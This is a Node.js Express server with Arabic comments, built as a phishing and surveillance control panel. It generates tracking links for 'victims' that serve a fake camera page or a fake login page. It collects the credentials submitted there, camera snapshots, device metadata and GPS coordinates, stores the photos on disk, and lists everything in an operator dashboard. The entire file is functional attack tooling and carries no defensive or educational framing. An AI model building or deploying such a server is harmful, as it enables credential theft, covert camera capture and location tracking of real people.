const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();

app.set('trust proxy', 1);

app.use(express.json({ limit: '20mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const DIR = path.join(__dirname, 'captures');
if (!fs.existsSync(DIR)) fs.mkdirSync(DIR);

const victims = new Map();

function newVictim(type) {
  const id = crypto.randomBytes(4).toString('hex');
  victims.set(id, {
    id,
    type: type || 'camera',
    created: Date.now(),
    creds: [],
    frames: [],
    meta: [],
    location: null,
    seen: false,
    seenFrames: 0,
    opened: false
  });
  return id;
}

// توليد رابط جديد — https دائماً
app.get('/newlink', (req, res) => {
  const type = req.query.type || 'camera';
  const id = newVictim(type);
  const baseUrl = `https://${req.get('host')}`;
  res.json({ id, url: `${baseUrl}/p/${id}` });
});

// صفحة الضحية — camera = cm.html، غيرها = login.html
app.get('/p/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).send('not found');
  if (!v.opened) {
    v.opened = true;
    v.created = Date.now();
  }
  const page = v.type === 'camera' ? 'cm.html' : 'login.html';
  res.sendFile(path.join(__dirname, 'public', page));
});

// استقبال بيانات الاعتماد
app.post('/api/creds/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.creds.push({ ...req.body, ts: Date.now() });
  v.seen = false;
  console.log('[CREDS]', req.params.id, v.type, req.body);
  res.json({ ok: true });
});

// استقبال الصور
app.post('/api/frame/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.image || '').replace(/^data:image\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const facing = req.body.facing || 'front';
  const name = `${req.params.id}_${facing}_${Date.now()}.jpg`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.frames.push({ file: name, facing, ts: Date.now() });
  v.seen = false;
  res.json({ ok: true });
});

// استقبال معلومات الجهاز
app.post('/api/meta/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.meta.push({ ...req.body, ts: Date.now() });
  res.json({ ok: true });
});

// استقبال الموقع
app.post('/api/loc/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.location = { lat: req.body.lat, lon: req.body.lon, acc: req.body.acc, ts: Date.now() };
  v.seen = false;
  res.json({ ok: true });
});

// كل الضحايا — بس اللي فتحوا الرابط
app.get('/api/victims', (req, res) => {
  res.json([...victims.values()]
    .filter(v => v.opened)
    .map(v => ({
      id: v.id,
      type: v.type || 'camera',
      created: v.created,
      credsCount: v.creds.length,
      framesCount: v.frames.length,
      lastCred: v.creds[v.creds.length - 1] || null,
      lastFrame: v.frames[v.frames.length - 1]?.file || null,
      hasLocation: !!v.location,
      seen: v.seen
    })));
});

// ضحية واحدة — تفاصيل كاملة
app.get('/api/victim/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  res.json({
    id: v.id,
    type: v.type,
    created: v.created,
    creds: v.creds,
    meta: v.meta,
    location: v.location,
    frames: v.frames
  });
});

// عرض الصورة
app.get('/frame/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

// صفحة رئيسية
app.get('/', (req, res) => {
  res.send(`<h1>Panel Server Running</h1><p>Victims: ${[...victims.values()].filter(v => v.opened).length}</p><p><a href="/newlink?type=camera">/newlink?type=camera</a> | <a href="/api/victims">/api/victims</a></p>`);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => console.log(`[+] server on ${PORT}`));
